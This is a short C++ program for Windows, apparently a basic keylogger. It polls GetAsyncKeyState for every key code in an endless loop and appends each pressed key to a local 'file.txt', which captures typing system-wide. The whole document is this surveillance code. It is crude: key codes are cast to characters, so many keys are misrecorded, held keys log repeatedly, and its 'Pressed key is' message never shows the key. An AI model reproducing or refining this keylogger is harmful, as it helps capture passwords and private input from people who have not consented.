#include <windows.h>
#include <iostream>
#include <conio.h>
#include <fstream>

using namespace std;

int main()
	{
	ofstream file("file.txt",std::ios::app);
  	if(!file.is_open())
	{
	cerr<<"Error while opening the file"<<endl;
	return 1;
	}
cout<<"Enter your keys: "<<endl;
while(true)
{
for (int i=0;i<256;++i){
if(GetAsyncKeyState(i)& 0x8000){
char keychar= static_cast<char>(i);
cout<<"Pressed key is "<<endl;
file<<keychar;
file.flush();
}
}
Sleep(70);
}
file.close();
return 0;
}